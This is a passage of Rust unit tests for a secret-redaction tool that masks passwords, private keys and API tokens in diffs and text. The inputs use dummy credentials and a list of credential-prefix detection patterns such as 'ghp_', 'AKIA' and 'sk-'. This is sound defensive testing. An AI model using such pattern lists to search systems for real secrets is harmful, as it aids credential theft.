        let d = format!(
            "@@ -10,3 +10,4 @@ fn a()\n ctx\n-password: Old12345\n+password: New12345\n+-----BEGIN PRIVATE KEY-----\n+{k}\n@@ -40 +41 @@\n+{k}\n\\ No newline at end of file"
        );
        let (t, marks) = diff(&d);
        assert_eq!(t.split('\n').count(), d.split('\n').count());
        assert!(t.contains("\n-password: [redacted: credential field]\n+password: [redacted: credential field]\n"));
        let rows = diff_rows(&d);
        let at: Vec<_> = marks.iter().map(|m| (rows[m.row], m.kind)).collect();
        assert_eq!(
            at,
            [
                (Some((11, true)), "credential field"),
                (Some((11, false)), "credential field"),
                (Some((13, false)), "PRIVATE KEY"),
            ],
            "the key state does not leak into the next hunk"
        );
        assert_eq!(rows[8], None);
    }

    /// diff 的舊、新版本各自判斷：輪替的 Kubernetes 密碼兩邊都遮
    #[test]
    fn both_sides_of_a_rotated_secret_are_redacted() {
        let d =
            "@@ -1,2 +1,2 @@\n - name: DB_PASSWORD\n-  value: oldpass123\n+  value: newpass456\n   value: abc123def";
        assert_eq!(
            diff(d).0,
            "@@ -1,2 +1,2 @@\n - name: DB_PASSWORD\n-  value: [redacted: credential field]\n+  value: [redacted: credential field]\n   value: abc123def"
        );
        let k = b64(64);
        let d = format!("@@ -1,4 +1,3 @@\n -----BEGIN PRIVATE KEY-----\n-{k}\n------END PRIVATE KEY-----\n+{k}\n");
        assert_eq!(diff(&d).1.len(), 2);
    }

    #[test]
    fn reports_never_hold_the_secret_and_are_capped() {
        let mut r = Report::default();
        for i in 0..MAX_LISTED + 3 {
            r.add(format!("a:{i}"), "AKIA");
        }
        let mut out = json!({});
        r.put(&mut out);
        assert_eq!(out["redacted"].as_array().unwrap().len(), MAX_LISTED);
        assert_eq!(out["redacted_count"], MAX_LISTED + 3);
        let mut out = json!({});
        Report::default().put(&mut out);
        assert_eq!(out, json!({}));
    }

    /// 惡意的長行 (重複的前綴、欄位名稱、網址) 不會變成平方時間，也不會切在字元中間
    #[test]
    fn hostile_lines_are_scanned_quickly() {
        let start = std::time::Instant::now();
        for unit in [
            "ghp_",
            "eyJ",
            "token=",
            "password=\"",
            "password=\"密",
            "://a:",
            "bearer ",
            "-----BEGIN ",
            "--token ",
            ":",
            "密=碼:",
            "sk-",
            "sk-1",
            "name: a=",
            "token=a(",
            "\\\"token\\\":",
            "<token>",
        ] {
            let s = unit.repeat(1_000_000 / unit.len());
            let (t, _) = text(&s);
            assert!(!t.is_empty());
        }
        assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
    }
}
